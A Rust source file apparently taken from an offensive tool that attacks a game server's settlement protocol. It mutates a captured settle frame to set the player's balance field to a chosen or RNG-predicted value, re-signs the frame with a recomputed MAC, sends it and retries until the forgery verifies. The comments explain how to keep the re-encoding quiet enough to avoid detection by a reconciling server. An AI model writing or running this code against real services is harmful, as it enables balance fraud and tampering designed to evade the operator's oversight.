//! `forge`: in-place byte mutation of a real settle frame.
//!
//! The template is a frame that already worked. The delta is written at the field offset the
//! schema found, only the touched field and its ancestors are re-encoded, and the tag is
//! recomputed over the plan's mac range. Re-serializing the whole message is what loses padding
//! and default-encoded fields, and that is exactly what a reconciling server notices.

use std::time::Duration;

use bytes::Bytes;

use crate::lane::{Artifact, ArtifactSink, Fut, Lane, LaneOutcome, StrikeCtx};
use crate::proto::wire::{self, Edit};
use crate::sign::{self, SignPlan};

/// `forge` retries while the schema confidence is under 0.7.
pub const RETRY: Duration = Duration::from_secs(2);
/// Attempts before the lane gives up and leaves the win to a sibling.
pub const ATTEMPTS: usize = 4;

pub struct Forge;

/// Build the frame: edit `field` to `new_value`, then re-tag over the new body length.
pub fn build(template: &[u8], field: u32, new_value: u64, plan: &SignPlan) -> Option<Bytes> {
    let tagged = plan.len > 0 && plan.off > 0 && template.len() >= plan.off;
    let body = if tagged {
        &template[..plan.off]
    } else {
        template
    };
    let mut out = wire::rebuild(
        body,
        &[Edit {
            path: vec![field],
            value: new_value,
        }],
    )?;
    if plan.len > 0 {
        // The tag goes after the rebuilt body, not at the template's old offset: the varint width
        // may have changed and the body grew or shrank with it.
        let mut moved = plan.clone();
        moved.off = out.len();
        moved.mac_range = 0..out.len();
        if !sign::apply(&moved, &mut out) {
            return None;
        }
    }
    Some(Bytes::from(out))
}

impl Lane for Forge {
    fn name(&self) -> &'static str {
        "forge"
    }

    fn run<'a>(&'a self, ctx: &'a StrikeCtx, sink: ArtifactSink) -> Fut<'a, LaneOutcome> {
        Box::pin(async move {
            let Some(template) = ctx.game.template.clone() else {
                return LaneOutcome {
                    proof: None,
                    note: "forge: no template frame".into(),
                };
            };
            let Some(field) = ctx.game.balance_field.or(ctx.schema.labels.balance) else {
                return LaneOutcome {
                    proof: None,
                    note: "forge: no balance field labelled".into(),
                };
            };
            // A recovered generator beats a blind target: `rng` publishes the next settle.
            let target = ctx
                .predicted()
                .map(|p| p as i64)
                .unwrap_or(ctx.game.baseline + ctx.expected)
                .max(0) as u64;
            let conn = match ctx.transport.connect().await {
                Ok(c) => c,
                Err(e) => {
                    return LaneOutcome {
                        proof: None,
                        note: format!("forge: connect: {e}"),
                    };
                }
            };
            sink.emit(Artifact::Plan(ctx.sign.clone()));

            let mut last = String::new();
            for attempt in 0..ATTEMPTS {
                if attempt > 0 {
                    tokio::time::sleep(RETRY).await;
                }
                let Some(frame) = build(&template.payload, field, target, &ctx.sign) else {
                    last = "forge: rebuild failed".into();
                    continue;
                };
                sink.emit(Artifact::Frame(crate::frame::Frame::new(
                    template.dir,
                    template.ts,
                    template.opcode,
                    frame.clone(),
                    conn,
                )));
                if let Err(e) = ctx.transport.send(conn, frame).await {
                    last = format!("forge: send: {e}");
                    continue;
                }
                let _ = ctx.transport.recv(conn).await;
                if let Some(proof) = ctx.prove().await {
                    return LaneOutcome {
                        proof: Some(proof),
                        note: format!("forge: proved on attempt {attempt}"),
                    };
                }
                last = format!("forge: attempt {attempt} did not verify");
            }
            LaneOutcome {
                proof: None,
                note: last,
            }
        })
    }
}
